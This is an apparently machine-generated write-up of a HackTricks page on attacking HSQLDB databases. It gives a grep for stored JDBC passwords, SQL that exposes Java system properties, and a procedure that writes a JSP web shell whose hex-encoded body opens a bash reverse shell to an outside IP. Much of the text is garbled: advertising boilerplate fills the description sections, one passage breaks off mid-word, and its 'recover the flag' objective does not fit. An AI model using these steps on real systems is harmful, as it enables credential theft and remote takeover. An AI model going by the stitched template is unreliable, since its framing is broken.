# Basic Information

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C58E9CC46CD4809B`
> Repository: shishirsub10/hacktricks
> Original path: network-services-pentesting/9001-pentesting-hsqldb.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/9001-pentesting-hsqldb.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos.

## Concept

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos.

## Objective

Reproduce the documented solution for Basic Information and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Default Settings
- Reading Java System Properties
- Write Content to File

## Tools

file

## Phases

### analysis: Default Settings

Note that by default this service is likely running in memory or is bound to localhost. If you found it, you probably exploited another service and are looking to escalate privileges. Default credentials are usually sa with a blank password. If you’ve exploited another service, search for possible credentials using Note the database name carefully - you’ll need it to connect.

**Expected:** grep -rP 'jdbc:hsqldb.*password.*' /path/to/search

### analysis: Reading Java System Properties

Create function: Execute function: You can find a list of system properties here.

**Expected:** CREATE FUNCTION getsystemproperty(IN key VARCHAR) RETURNS VARCHAR LANGUAGE JAVA
DETERMINISTIC NO SQL
EXTERNAL NAME 'CLASSPATH:java.lang.System.getProperty'
...
VALUES(getsystemproperty('user.name'))

### analysis: Write Content to File

You can use the com.sun.org.apache.xml.internal.security.utils.JavaUtils.writeBytesToFilename Java gadget located in the JDK \(auto loaded into the class path of the application\) to write hex-encoded items to disk via a custom procedure. Note the maximum size of 1024 bytes. Create procedure: Execute procedure: Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download Ha

**Expected:** CREATE PROCEDURE writetofile(IN paramString VARCHAR, IN paramArrayOfByte VARBINARY(1024))
LANGUAGE JAVA DETERMINISTIC NO SQL EXTERNAL NAME
'CLASSPATH:com.sun.org.apache.xml.internal.security.utils.JavaUtils.writeBytesToFilename'
...
call writetofile('/path/ROOT/shell.jsp', cast ('3c2540207061676520696d706f72743d226a6176612e696f2e2a2220253e0a3c250a202020537472696e6720636d64203d20222f62696e2f62617368202d69203e26202f6465762f7463702f3139322e3136382e3131392[...]' AS VARBINARY(1024)))

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `network-services-pentesting/9001-pentesting-hsqldb.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/9001-pentesting-hsqldb.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
